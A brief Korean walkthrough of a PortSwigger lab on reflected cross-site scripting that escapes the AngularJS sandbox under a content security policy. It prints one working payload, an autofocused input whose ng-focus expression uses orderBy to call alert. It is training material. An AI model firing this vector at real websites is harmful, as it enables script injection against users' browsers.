# AngularJS 샌드박스 탈출과 CSP가 있는 Reflected XSS

- 원문: [Lab](https://portswigger.net/web-security/cross-site-scripting/contexts/client-side-template-injection/lab-angular-sandbox-escape-and-csp)
- 난이도: 🔴 고급

> 실제 라이브 인스턴스에서 직접 푼 기록이 아니라, 랩의 동작 방식을 바탕으로 정리한 풀이입니다.
> 테이블·컬럼명, 컬럼 수, 차단 목록 등 구체적인 값은 인스턴스마다 다를 수 있으니 직접 확인하며 맞추세요.

## 목표

AngularJS 샌드박스 + CSP 환경에서 탈출.

## 풀이

CSP가 인라인을 막으므로 Angular 지시자(ng-focus 등)와 이벤트로 실행을 유도한다.

```
<input autofocus ng-focus="$event.composedPath()|orderBy:'(z=alert)(1)'">
```

## 포인트

- 고급 랩. CSP·Angular 버전에 따라 정확한 벡터가 다르니 치트시트 확인.
